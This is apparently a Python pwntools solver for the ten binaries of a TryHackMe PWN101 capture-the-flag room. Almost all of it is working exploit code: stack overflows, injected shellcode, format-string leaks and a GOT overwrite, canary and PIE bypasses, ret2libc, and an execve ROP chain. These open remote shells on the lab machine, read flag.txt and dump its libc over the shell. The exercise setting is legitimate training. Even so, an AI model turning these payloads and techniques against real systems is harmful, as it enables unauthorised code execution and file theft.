#!/usr/bin/env python3
"""Solve the ten PWN101 binaries supplied by the TryHackMe room.

Examples:
  python solve_pwn101.py 101 --local
  python solve_pwn101.py 101 --host MACHINE_IP --fetch-libc ./remote-libc.so.6
  python solve_pwn101.py 109 --host MACHINE_IP --libc ./remote-libc.so.6

Place this file beside the room's unmodified pwn101..pwn110 ELF files.
"""

import argparse
import base64
from pathlib import Path
import re
import time

from pwn import ELF, ROP, asm, context, fmtstr_payload, p32, p64, process, remote, shellcraft, u64

context.arch = "amd64"
context.log_level = "error"

ap = argparse.ArgumentParser()
ap.add_argument("challenge", type=int, choices=range(101, 111))
ap.add_argument("--host", help="Lab Machine IP; omit when using --local")
ap.add_argument("--local", action="store_true")
ap.add_argument("--libc", type=Path, help="Exact libc.so.6 from the Lab Machine (109)")
ap.add_argument("--fetch-libc", type=Path, help="Save the Lab Machine libc via an opened shell")
ap.add_argument("--port", type=int, help="Override the default port 9001..9010")
ap.add_argument("--binary-dir", type=Path, default=Path.cwd(), help="Directory holding the ten room binaries")
args = ap.parse_args()
if args.local == bool(args.host):
    ap.error("choose exactly one of --local and --host")

binary = args.binary_dir / f"pwn{args.challenge}"
elf = ELF(str(binary), checksec=False)
port = args.port or 9000 + (args.challenge - 100)
p = process(str(binary)) if args.local else remote(args.host, port)


def shell_result():
    """Run a benign marker locally, or read the challenge flag remotely."""
    time.sleep(0.2)
    if args.local:
        command = b"echo CODX_LOCAL_SHELL"
    else:
        command = b"pwd; cat flag.txt 2>/dev/null; echo __CODX_FLAG_END__"
    p.sendline(command)
    result = p.recvuntil(b"CODX_LOCAL_SHELL" if args.local else b"__CODX_FLAG_END__", timeout=5)
    print(result.decode("utf-8", errors="replace"))

    if args.fetch_libc:
        p.sendline(b"base64 -w0 /lib/x86_64-linux-gnu/libc.so.6; echo __CODX_LIBC_END__")
        encoded = p.recvuntil(b"__CODX_LIBC_END__", timeout=30).split(b"__CODX_LIBC_END__")[0]
        args.fetch_libc.write_bytes(base64.b64decode(encoded.strip()))
        print(f"Saved libc to {args.fetch_libc}")


if args.challenge == 101:
    p.sendline(b"A" * 60 + b"B")
    shell_result()

elif args.challenge == 102:
    p.sendline(b"A" * 104 + p32(0xc0d3) + p32(0xc0ff33))
    shell_result()

elif args.challenge == 103:
    p.sendline(b"3")
    p.sendline(b"A" * 40 + p64(0x401016) + p64(elf.symbols["admins_only"]))
    shell_result()

elif args.challenge == 104:
    p.recvuntil(b"waiting for you at ")
    buffer = int(p.recvline().strip(), 16)
    code = asm(shellcraft.sh())
    p.sendline(code.ljust(88, b"A") + p64(buffer))
    shell_result()

elif args.challenge == 105:
    p.sendline(b"2147483647")
    p.sendline(b"1")
    shell_result()

elif args.challenge == 106:
    p.sendline(b"%6$p.%7$p.%8$p.%9$p")
    output = p.recvall(timeout=2)
    values = re.findall(rb"0x[0-9a-f]+", output)[-4:]
    if len(values) != 4:
        raise RuntimeError(f"Expected four stack words, got: {output!r}")
    candidate = b"".join(p64(int(word, 16)) for word in values)
    if b"}" not in candidate:
        p2 = process(str(binary)) if args.local else remote(args.host, port)
        p2.sendline(b"%10$p.%11$p.%12$p.%13$p")
        continuation = p2.recvall(timeout=2)
        more = re.findall(rb"0x[0-9a-f]+", continuation)[-4:]
        if len(more) != 4:
            raise RuntimeError(f"Expected four continuation words, got: {continuation!r}")
        candidate += b"".join(p64(int(word, 16)) for word in more)
        p2.close()
    candidate = candidate.split(b"}", 1)[0] + b"}" if b"}" in candidate else candidate.split(b"\0", 1)[0]
    print(candidate.decode("utf-8", errors="replace"))

elif args.challenge == 107:
    # Ubuntu 20.04 places main at stack argument 19; the local Kali libc uses 17.
    main_arg = 17 if args.local else 19
    p.sendline(f"%13$p.%{main_arg}$p".encode())
    p.recvuntil(b"Your current streak: ")
    first, second = p.recvline().strip().split(b".", 1)
    canary = int(first, 16)
    pie = int(second, 16) - elf.symbols["main"]
    if pie & 0xfff:
        raise RuntimeError("PIE leak did not resolve to a page-aligned base")
    ret = ROP(elf).find_gadget(["ret"]).address
    payload = b"A" * 24 + p64(canary) + b"B" * 8 + p64(pie + ret) + p64(pie + elf.symbols["get_streak"])
    p.sendline(payload)
    shell_result()

elif args.challenge == 108:
    payload = fmtstr_payload(10, {elf.got["puts"]: elf.symbols["holidays"]}, write_size="short")
    if len(payload) > 100:
        raise RuntimeError("Format payload exceeds the input buffer")
    p.sendline(b"REG")
    p.recvuntil(b"Your Reg No")
    p.sendline(payload)
    shell_result()

elif args.challenge == 109:
    if not args.libc:
        ap.error("challenge 109 needs --libc with the exact Lab Machine library")
    libc = ELF(str(args.libc), checksec=False)
    rop = ROP(elf)
    pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address
    ret = rop.find_gadget(["ret"]).address
    p.recvuntil(b"Go ahead ")
    p.recvline()
    first = b"A" * 40 + p64(pop_rdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.symbols["main"])
    p.sendline(first)
    leak = u64(p.recvline().rstrip(b"\n").ljust(8, b"\0"))
    libc.address = leak - libc.symbols["puts"]
    if libc.address & 0xfff:
        raise RuntimeError("The supplied libc does not match the Lab Machine")
    p.recvuntil(b"Go ahead ")
    p.recvline()
    sh = next(libc.search(b"/bin/sh\0"))
    second = b"A" * 40 + p64(ret) + p64(pop_rdi) + p64(sh) + p64(libc.symbols["system"])
    p.sendline(second)
    shell_result()

elif args.challenge == 110:
    rop = ROP(elf)
    gadget = lambda sequence: rop.find_gadget(sequence).address
    bss = elf.bss() + 0x100
    chain = [
        gadget(["ret"]),
        gadget(["pop rdi", "ret"]), bss, elf.symbols["gets"],
        gadget(["pop rax", "ret"]), 59,
        gadget(["pop rdi", "ret"]), bss,
        gadget(["pop rsi", "ret"]), 0,
        gadget(["pop rdx", "ret"]), 0,
        next(elf.search(b"\x0f\x05")),
    ]
    p.sendline(b"A" * 40 + b"".join(map(p64, chain)))
    time.sleep(0.2)
    p.sendline(b"/bin/sh")
    shell_result()

p.close()
